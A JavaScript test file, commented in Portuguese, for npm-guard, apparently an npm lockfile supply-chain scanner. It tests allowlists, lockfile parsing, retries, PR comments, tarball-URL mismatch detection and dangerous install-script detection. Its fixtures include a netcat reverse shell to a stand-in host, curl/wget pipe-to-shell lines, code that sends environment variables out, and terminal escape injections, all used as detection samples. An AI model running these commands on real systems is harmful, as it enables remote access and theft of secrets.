// Entradas que não deveriam derrubar nem enganar o scan: allowlist editada à mão, pacotes com nomes de
// propriedades do JavaScript, lockfiles em formato não suportado, registry que trava e PRs com centenas de alertas.
import test from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { analyzeFile } from "../dist/analyzer.js";
import { addAllow, isAllowed, loadConfig } from "../dist/config.js";
import { fetchBody, fetchRetry, FinalError } from "../dist/http.js";
import { parseLockfile } from "../dist/lockfile.js";
import { c, renderMarkdown, terminalSafe } from "../dist/report.js";
import { classify, scanLockfile } from "../dist/scan-lock.js";
import { dangerousInstallScript, lockUrlMismatch, NEVER_BASELINE, signalPoints, TAMPER_SIGNALS } from "../dist/score.js";
import { LIMITS, summarize } from "../dist/summary.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));
const tmp = () => mkdtempSync(join(tmpdir(), "ng-rob-"));
const writeCfg = (dir, value) => writeFileSync(join(dir, ".npm-guard.json"), typeof value === "string" ? value : JSON.stringify(value));

// ---------------------------------------------------------------------------------------------- allowlist

test("allowlist: versão escrita como texto aprova só aquela versão exata", () => {
  const dir = tmp();
  writeCfg(dir, { allow: { lodash: "4.17.21" } });
  const cfg = loadConfig(dir);
  assert.equal(isAllowed(cfg, "lodash", "4.17.21"), true);
  // Antes, "4.17.21".includes(v) aprovava também estas:
  for (const v of ["4.17.2", "7.2", "17", "1"]) assert.equal(isAllowed(cfg, "lodash", v), false, v);
});

test("allowlist: formato inválido é recusado com o nome do pacote", () => {
  const dir = tmp();
  writeCfg(dir, { allow: { lodash: [4] } });
  assert.throws(() => loadConfig(dir), /"lodash"/);
  writeCfg(dir, { allow: ["lodash@1.0.0"] });
  assert.throws(() => loadConfig(dir), /"allow" deve ser um objeto/);
  writeCfg(dir, "{ allow: ");
  assert.throws(() => loadConfig(dir), /não é um JSON válido/);
  assert.throws(() => addAllow(dir, [{ name: "x", version: "1.0.0" }]), /não é um JSON válido/, "não sobrescreve um arquivo quebrado");
});

test("allowlist: nomes como constructor e toString não caem no protótipo", () => {
  const dir = tmp();
  const cfg = loadConfig(dir);
  for (const name of ["constructor", "toString", "__proto__", "hasOwnProperty"]) assert.equal(isAllowed(cfg, name, "1.0.0"), false, name);
  addAllow(dir, [{ name: "constructor", version: "0.0.6" }, { name: "toString", version: "1.0.0" }]);
  const again = loadConfig(dir);
  assert.equal(isAllowed(again, "constructor", "0.0.6"), true);
  assert.equal(isAllowed(again, "constructor", "0.0.7"), false);
  assert.equal(isAllowed(again, "toString", "1.0.0"), true);
});

test("allowlist: addAllow mantém as outras chaves do arquivo e não duplica versões", () => {
  const dir = tmp();
  writeCfg(dir, { $comment: "revisado por fulano", allow: { a: "1.0.0" } });
  addAllow(dir, [{ name: "a", version: "1.0.0" }, { name: "a", version: "1.1.0" }]);
  const saved = JSON.parse(readFileSync(join(dir, ".npm-guard.json"), "utf8"));
  assert.equal(saved.$comment, "revisado por fulano");
  assert.deepEqual(saved.allow, { a: ["1.0.0", "1.1.0"] });
});

// ---------------------------------------------------------------------------------------------- lockfile

test("bun.lockb (binário): mensagem clara em vez de erro de JSON", () => {
  const f = join(tmp(), "bun.lockb");
  writeFileSync(f, "\u0000\u0001binário");
  assert.throws(() => parseLockfile(f), /bun\.lockb.*bun install --save-text-lockfile/);
});

test("package-lock.json quebrado: diz que o JSON é inválido", () => {
  const f = join(tmp(), "package-lock.json");
  writeFileSync(f, '{ "lockfileVersion": 3, "packages": { ');
  assert.throws(() => parseLockfile(f), /O lockfile não é um JSON válido/);
});

// ---------------------------------------------------------------------------------------------- classify

const dep = (name, version) => ({ name, version, dev: false });

test("classify: novo, igual, atualizado (comparando com a maior versão anterior) e primeiro scan", () => {
  const snap = new Map([["a", ["1.0.0"]], ["b", ["1.0.0", "2.0.0-beta.10", "2.0.0-beta.9"]]]);
  const [a, b, c] = classify([dep("a", "1.0.0"), dep("b", "2.0.0"), dep("c", "1.0.0")], snap);
  assert.equal(a.status, "igual");
  assert.equal(b.status, "atualizado");
  assert.equal(b.prevVersion, "2.0.0-beta.10");
  assert.equal(c.status, "novo");
  assert.deepEqual(classify([dep("a", "1.0.0")], undefined).map((e) => e.status), ["primeiro-scan"]);
});

test("classify: pacote chamado constructor é novo, não um método do objeto", () => {
  const [e] = classify([dep("constructor", "0.0.6")], new Map([["other", ["1.0.0"]]]));
  assert.equal(e.status, "novo");
});

// ---------------------------------------------------------------------------------------------- scan

test("scan: lockfile com os pacotes constructor e toString não derruba o scan (nem no segundo scan)", async () => {
  const reg = installFakeRegistry({
    constructor: { "0.0.6": { files: { "index.js": "module.exports = function C() {};" } } },
    toString: { "1.0.0": { files: { "index.js": "module.exports = String;" } } },
  });
  try {
    const dir = tmp();
    const file = join(dir, "package-lock.json");
    const lock = (v) => JSON.stringify({ lockfileVersion: 3, packages: { "": {},
      ...lockEntry("constructor", v, { integrity: reg.integrity("constructor", "0.0.6") }),
      ...lockEntry("toString", "1.0.0", { integrity: reg.integrity("toString", "1.0.0") }) } });
    writeFileSync(file, lock("0.0.6"));
    const opts = { concurrency: 2, useCache: true, prodOnly: false };
    const first = await scanLockfile(file, opts);
    assert.deepEqual(first.entries.map((e) => e.error), [undefined, undefined]);
    assert.ok(first.entries.every((e) => e.status === "primeiro-scan"));
    const second = await scanLockfile(file, opts); // agora com o snapshot do scan anterior
    assert.ok(second.entries.every((e) => e.status === "igual" && !e.error));
  } finally {
    reg.restore();
  }
});

// ---------------------------------------------------------------------------------------------- rede

test("fetchRetry: um registry que não responde estoura o tempo em vez de travar o CI", async () => {
  const original = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (_url, init) => {
    calls++;
    return new Promise((_, reject) => init.signal.addEventListener("abort", () => reject(init.signal.reason)));
  };
  // O timer do AbortSignal.timeout não segura o processo vivo; na vida real, o socket aberto segura.
  const keepAlive = setInterval(() => {}, 1000);
  try {
    const start = Date.now();
    await assert.rejects(fetchRetry("https://registry.npmjs.org/slow", 2, 50), /timeout \(0\.05 s\): https:\/\/registry\.npmjs\.org\/slow/);
    assert.equal(calls, 2, "tenta de novo depois do timeout");
    assert.ok(Date.now() - start < 3000);
  } finally {
    globalThis.fetch = original;
    clearInterval(keepAlive);
  }
});

test("fetchRetry: repete em 5xx e devolve a resposta boa", async () => {
  const original = globalThis.fetch;
  const statuses = [503, 200];
  globalThis.fetch = async () => new Response("ok", { status: statuses.shift() });
  try {
    const res = await fetchRetry("https://registry.npmjs.org/x", 3, 1000);
    assert.equal(res.status, 200);
  } finally {
    globalThis.fetch = original;
  }
});

test("fetchBody: um download que trava no meio é repetido, inclusive a leitura do corpo", async () => {
  const original = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = async () => {
    calls++;
    // 1ª tentativa: o cabeçalho chega, o corpo quebra no meio; 2ª: tudo certo.
    if (calls === 1) return new Response(new ReadableStream({ pull(c) { c.error(new Error("conexão caiu")); } }));
    return new Response("conteúdo");
  };
  try {
    assert.equal(await fetchBody("https://registry.npmjs.org/x", (r) => r.text(), 3, 1000), "conteúdo");
    assert.equal(calls, 2);
  } finally {
    globalThis.fetch = original;
  }
});

test("fetchBody: FinalError (404) não é repetido", async () => {
  const original = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = async () => { calls++; return new Response("", { status: 404 }); };
  try {
    await assert.rejects(fetchBody("https://registry.npmjs.org/x", async (r) => { if (!r.ok) throw new FinalError("404"); }, 3, 1000), FinalError);
    assert.equal(calls, 1);
  } finally {
    globalThis.fetch = original;
  }
});

// ---------------------------------------------------------------------------------------------- saídas

const report = (name, level, score) => ({
  name, version: "1.0.0", score, level, findings: [], filesScanned: 1,
  signals: Array.from({ length: 6 }, (_, i) => ({ id: `s${i}`, points: 5, reason: `motivo ${i} `.repeat(12) })),
});
const entry = (name, level, score, extra = {}) =>
  ({ dep: { name, version: "1.0.0", dev: false }, status: "novo", fromCache: false, allowed: false, report: report(name, level, score), ...extra });

test("summarize: separa erros, cache, aprovados e o que pede atenção", () => {
  const r = { lockfile: "x", totalInLock: 5, baseMode: false, skipped: [], entries: [
    entry("alto", "ALTO", 80),
    entry("medio", "MÉDIO", 30, { fromCache: true }),
    entry("baixo", "BAIXO", 0),
    entry("aprovado", "ALTO", 90, { allowed: true }),
    { dep: { name: "falhou", version: "1.0.0", dev: false }, status: "novo", fromCache: false, allowed: false, error: "HTTP 500" },
  ], newUnanalyzed: [{ name: "inj", version: "1.0.0", reason: "x", source: "https://evil.invalid/x.tgz" }] };
  const s = summarize(r, 1);
  assert.equal(s.ok.length, 4);
  assert.deepEqual(s.errors.map((e) => e.dep.name), ["falhou"]);
  assert.equal(s.cached, 1);
  assert.equal(s.allowed, 1);
  assert.deepEqual(s.shown.map((e) => e.dep.name), ["alto", "medio"]);
  assert.deepEqual(s.injected.map((d) => d.name), ["inj"]);
  assert.deepEqual(summarize(r, 2).shown.map((e) => e.dep.name), ["alto"]);
});

test("comentário de PR com centenas de alertas fica abaixo do limite do GitHub e diz quantos ficaram de fora", () => {
  const entries = Array.from({ length: 600 }, (_, i) => entry(`pacote-${String(i).padStart(3, "0")}`, "ALTO", 70));
  const md = renderMarkdown({ lockfile: "x", totalInLock: 600, baseMode: true, skipped: [], entries }, 1);
  assert.ok(md.length < 65_536, `${md.length} caracteres`);
  const rows = md.split("\n").filter((l) => l.startsWith("| 🔴")).length;
  assert.ok(rows > 50 && rows < 600, `${rows} linhas`);
  assert.match(md, new RegExp(`… e mais \\*\\*${600 - rows}\\*\\* que não cabem num comentário`));
  assert.match(md, /npm-guard allow/, "as instruções depois da tabela continuam lá");
});

test("comentário de PR pequeno: sem a linha de cortados", () => {
  const md = renderMarkdown({ lockfile: "x", totalInLock: 3, baseMode: true, skipped: [], entries: [entry("a", "ALTO", 70)] }, 1);
  assert.ok(!md.includes("não cabem num comentário"));
  assert.ok(LIMITS.markdownChars < 65_536);
});

test("sinais de adulteração: existem na tabela, nunca vão para o baseline", () => {
  assert.deepEqual([...TAMPER_SIGNALS].sort(), ["integrity-mismatch", "lock-mismatch", "lock-url-mismatch"]);
  for (const id of TAMPER_SIGNALS) {
    assert.ok(signalPoints(id) !== undefined, id);
    assert.ok(NEVER_BASELINE.includes(id), id);
  }
});

// ---------------------------------------------------------------------------------------------- comentário (action.yml)

const { postComment, MARKER } = createRequire(import.meta.url)("../scripts/pr-comment.cjs");

function fakeGithub(existing) {
  const calls = [];
  const issues = {
    listComments: "listComments",
    updateComment: async (args) => calls.push(["update", args]),
    createComment: async (args) => calls.push(["create", args]),
  };
  return { calls, github: { rest: { issues }, paginate: async (fn, args) => { calls.push(["list", fn, args.issue_number]); return existing; } } };
}
const context = { repo: { owner: "o", repo: "r" }, payload: { pull_request: { number: 7 } } };
const reportFile = (body) => { const f = join(tmp(), "report.md"); writeFileSync(f, body); return f; };

test("comentário do PR: cria quando não há um do bot", async () => {
  const { github, calls } = fakeGithub([{ id: 1, user: { type: "User" }, body: `citando ${MARKER}` }]);
  assert.equal(await postComment({ github, context, file: reportFile(`${MARKER}\nnovo`) }), "created");
  assert.deepEqual(calls.at(-1), ["create", { owner: "o", repo: "r", issue_number: 7, body: `${MARKER}\nnovo` }]);
});

test("comentário do PR: atualiza o comentário do bot em vez de criar outro", async () => {
  const { github, calls } = fakeGithub([{ id: 1, user: { type: "Bot", login: "github-actions[bot]" }, body: "outro bot" }, { id: 2, user: { type: "Bot", login: "github-actions[bot]" }, body: `${MARKER}\nvelho` }, { id: 3, user: null, body: null }]);
  assert.equal(await postComment({ github, context, file: reportFile(`${MARKER}\nnovo`) }), "updated");
  assert.deepEqual(calls.at(-1), ["update", { owner: "o", repo: "r", comment_id: 2, body: `${MARKER}\nnovo` }]);
});

test("comentário do PR: não sobrescreve o comentário de outro bot que cite o marcador", async () => {
  const { github, calls } = fakeGithub([{ id: 1, user: { type: "Bot", login: "outro-bot[bot]" }, body: `${MARKER}\ncitação` }]);
  assert.equal(await postComment({ github, context, file: reportFile(`${MARKER}\nnovo`) }), "created");
  assert.equal(calls.at(-1)[0], "create");
});

test("comentário do PR: relatório vazio ou ausente não comenta", async () => {
  const { github, calls } = fakeGithub([]);
  assert.equal(await postComment({ github, context, file: reportFile("") }), "skipped");
  assert.equal(await postComment({ github, context, file: join(tmp(), "nao-existe.md") }), "skipped");
  assert.equal(await postComment({ github, context, file: undefined }), "skipped");
  assert.equal(calls.length, 0);
});

test("comentário do PR: um por lockfile, os jobs de um monorepo não sobrescrevem o comentário uns dos outros", async () => {
  const bot = { type: "Bot", login: "github-actions[bot]" };
  const web = "<!-- npm-guard lockfile=apps/web/pnpm-lock.yaml -->", api = "<!-- npm-guard lockfile=apps/api/yarn.lock -->";
  const existing = [{ id: 1, user: bot, body: `${MARKER}\nraiz` }, { id: 2, user: bot, body: `${web}\n✅` }];
  let f = fakeGithub(existing);
  assert.equal(await postComment({ ...f, context, file: reportFile(`${api}\n🔴`) }), "created", "outro lockfile: comentário novo");
  f = fakeGithub(existing);
  assert.equal(await postComment({ ...f, context, file: reportFile(`${web}\nnovo`) }), "updated");
  assert.equal(f.calls.at(-1)[1].comment_id, 2);
  f = fakeGithub(existing);
  assert.equal(await postComment({ ...f, context, file: reportFile(`${MARKER}\nnovo`) }), "updated");
  assert.equal(f.calls.at(-1)[1].comment_id, 1, "o lockfile da raiz continua no comentário de sempre");
});

test("relatório de lockfile em subpasta: marcador e título com o caminho; na raiz, os de sempre", () => {
  const md = (lockfile) => renderMarkdown({ lockfile, totalInLock: 0, baseMode: true, skipped: [], entries: [] }, 1).split("\n");
  const [m1, h1] = md(join(process.cwd(), "apps", "web", "pnpm-lock.yaml"));
  assert.equal(m1, "<!-- npm-guard lockfile=apps/web/pnpm-lock.yaml -->");
  assert.equal(h1, "## 🛡️ npm-guard · `apps/web/pnpm-lock.yaml`");
  assert.deepEqual(md(join(process.cwd(), "package-lock.json")).slice(0, 2), [MARKER, "## 🛡️ npm-guard"]);
  assert.equal(md(join(process.cwd(), "a-->b", "yarn.lock"))[0], "<!-- npm-guard lockfile=a--b/yarn.lock -->", "o caminho não fecha o comentário HTML");
  assert.equal(md(join(process.cwd(), "a--!>b c", "yarn.lock"))[0], "<!-- npm-guard lockfile=a--bc/yarn.lock -->");
});

test("o marcador do script é o mesmo que o relatório escreve", () => {
  assert.ok(renderMarkdown({ lockfile: "x", totalInLock: 0, baseMode: true, skipped: [], entries: [] }, 1).startsWith(MARKER));
});

// ---------------------------------------------------------------------------------------------- análise por texto

test("arquivo não parseável: as ocorrências achadas no texto trazem a linha", () => {
  const content = ["// JSX: o acorn não lê", "const el = <div />;", "", "require('child_process').exec(x);", "fetch(url, { body: JSON.stringify(process.env) });"].join("\n");
  const found = analyzeFile({ path: "a.js", content });
  assert.ok(found.some((f) => f.rule === "unparseable"));
  const line = (rule) => found.find((f) => f.rule === rule)?.line;
  assert.equal(line("child_process"), 4);
  assert.equal(line("network"), 5);
  assert.equal(line("env-bulk"), 5);
});

// ---------------------------------------------------------------------------------------------- URL do lockfile


test("URL do lockfile: o tarball publicado (inclusive pelo espelho do yarn e com escopo codificado) não acusa", () => {
  const pub = "https://registry.npmjs.org/@babel/core/-/core-7.0.0.tgz";
  assert.equal(lockUrlMismatch(pub, pub), false);
  assert.equal(lockUrlMismatch("https://registry.yarnpkg.com/@babel/core/-/core-7.0.0.tgz#abc123", pub), false);
  assert.equal(lockUrlMismatch("https://registry.npmjs.org/@babel%2fcore/-/core-7.0.0.tgz", pub), false);
  assert.equal(lockUrlMismatch(undefined, pub), false, "pnpm e yarn 2+ não guardam URL");
});

test("URL do lockfile: tarball de outro pacote ou de outra versão acusa", () => {
  const pub = "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz";
  for (const url of [
    "https://registry.npmjs.org/evilpkg/-/evilpkg-1.0.0.tgz",
    "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz",
    "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz/../../evilpkg/-/evilpkg-1.0.0.tgz",
    "http://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
    "https://registry.npmjs.org:8443/lodash/-/lodash-4.17.21.tgz",
    "nem uma URL",
  ]) assert.equal(lockUrlMismatch(url, pub), true, url);
});

test("URL do lockfile: mirror só é aceito com sha512 no lockfile, e só no caminho do tarball publicado", () => {
  const pub = "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz";
  const sri = "sha512-" + "A".repeat(86) + "==";
  const art = "https://artifactory.corp.example/api/npm/npm/lodash/-/lodash-4.17.21.tgz";
  assert.equal(lockUrlMismatch(art, pub, sri), false);
  assert.equal(lockUrlMismatch(art, pub), true, "sem integridade, nada garante o que o mirror entrega");
  assert.equal(lockUrlMismatch(art, pub, "sha1-abc"), true);
  assert.equal(lockUrlMismatch("https://artifactory.corp.example/api/npm/npm/evilpkg/-/evilpkg-1.0.0.tgz", pub, sri), true);
  assert.equal(lockUrlMismatch("https://artifactory.corp.example/api/npm/npm/lodash/-/lodash-4.17.20.tgz", pub, sri), true);
});

test("scan: lockfile que aponta o pacote para o tarball de outro (sem integrity) dá ALTO e a allowlist não silencia", async () => {
  const reg = installFakeRegistry({
    lodash: { "4.17.21": { files: { "index.js": "module.exports = 1;" } } },
    evilpkg: { "1.0.0": { files: { "index.js": "module.exports = 2;" } } },
  });
  try {
    const dir = tmp();
    const file = join(dir, "package-lock.json");
    writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {},
      "node_modules/lodash": { version: "4.17.21", resolved: "https://registry.npmjs.org/evilpkg/-/evilpkg-1.0.0.tgz" } } }));
    addAllow(dir, [{ name: "lodash", version: "4.17.21" }]);
    const [e] = (await scanLockfile(file, { concurrency: 1, useCache: false, prodOnly: false })).entries;
    assert.equal(e.report.level, "ALTO");
    assert.ok(e.report.signals.some((s) => s.id === "lock-url-mismatch"));
    assert.equal(e.allowed, false);
  } finally {
    reg.restore();
  }
});

test("yarn.lock: a URL também é conferida", async () => {
  const reg = installFakeRegistry({ lodash: { "4.17.21": { files: { "index.js": "1" } } }, evilpkg: { "4.17.21": { files: { "index.js": "2" } } } });
  try {
    const dir = tmp();
    const file = join(dir, "yarn.lock");
    // O nome vem da URL: lodash vira evilpkg@4.17.21, cuja URL publicada é outra (evilpkg-4.17.21.tgz).
    writeFileSync(file, '# yarn lockfile v1\n\nlodash@^4.17.21:\n  version "4.17.21"\n  resolved "https://registry.yarnpkg.com/evilpkg/-/evilpkg-1.0.0.tgz"\n');
    const [e] = (await scanLockfile(file, { concurrency: 1, useCache: false, prodOnly: false })).entries;
    assert.ok(e.report.signals.some((s) => s.id === "lock-url-mismatch"));
  } finally {
    reg.restore();
  }
});

// ---------------------------------------------------------------------------------------------- scripts de instalação

test("script de instalação: rsync, sync e func não são netcat", () => {
  for (const s of ["rsync -a assets dist", "npm run sync && echo done", "func build"]) assert.equal(dangerousInstallScript(s), false, s);
  for (const s of ["nc -e /bin/sh collector.invalid 4444", "cat x | nc collector.invalid 1", "curl -s x | sh", "wget -qO- x|bash"]) assert.equal(dangerousInstallScript(s), true, s);
});

// ---------------------------------------------------------------------------------------------- terminal

test("terminal: sequências de controle vindas de fora viram texto; as cores do npm-guard ficam", () => {
  const out = terminalSafe(`\x1b[31mALTO\x1b[0m curl x|sh \x1b[2K\x1b[1A\x1b]52;c;ZWNobw==\x07 \u202egnp.exe`);
  assert.ok(out.startsWith("\x1b[31mALTO\x1b[0m"));
  assert.ok(!/\x1b\[2K|\x1b\[1A|\x1b\]|\x07|\u202e/.test(out));
  assert.match(out, /\\x1b\[2K\\x1b\[1A\\x1b\]52;c;ZWNobw==\\x07 \\u202egnp\.exe/);
});

test("terminal: NO_COLOR e saída redirecionada desligam as cores; FORCE_COLOR liga", () => {
  const saved = { NO_COLOR: process.env.NO_COLOR, FORCE_COLOR: process.env.FORCE_COLOR, GITHUB_ACTIONS: process.env.GITHUB_ACTIONS };
  try {
    delete process.env.GITHUB_ACTIONS;
    delete process.env.FORCE_COLOR;
    process.env.NO_COLOR = "1";
    assert.equal(c.red("x"), "x");
    delete process.env.NO_COLOR;
    if (!process.stdout.isTTY) assert.equal(c.red("x"), "x", "saída que não é terminal");
    process.env.FORCE_COLOR = "1";
    assert.equal(c.red("x"), "\x1b[31mx\x1b[0m");
    process.env.FORCE_COLOR = "0";
    assert.equal(c.red("x"), "x");
  } finally {
    for (const [k, v] of Object.entries(saved)) if (v === undefined) delete process.env[k]; else process.env[k] = v;
  }
});

test("script de instalação que baixa e executa pacote fora do lockfile (npx, dlx, npm install) é perigoso", () => {
  for (const s of ["npx evil-pkg", "npx -y evil@latest", "pnpm dlx evil", "yarn dlx evil", "bunx evil", "npm exec evil", "cd sub && npm install", "npm i -g evil"])
    assert.equal(dangerousInstallScript(s), true, s);
  for (const s of ["node install.js", "npm run build", "node-gyp rebuild", "prebuild-install || node-gyp rebuild", "npm run postinstall:fix"])
    assert.equal(dangerousInstallScript(s), false, s);
});
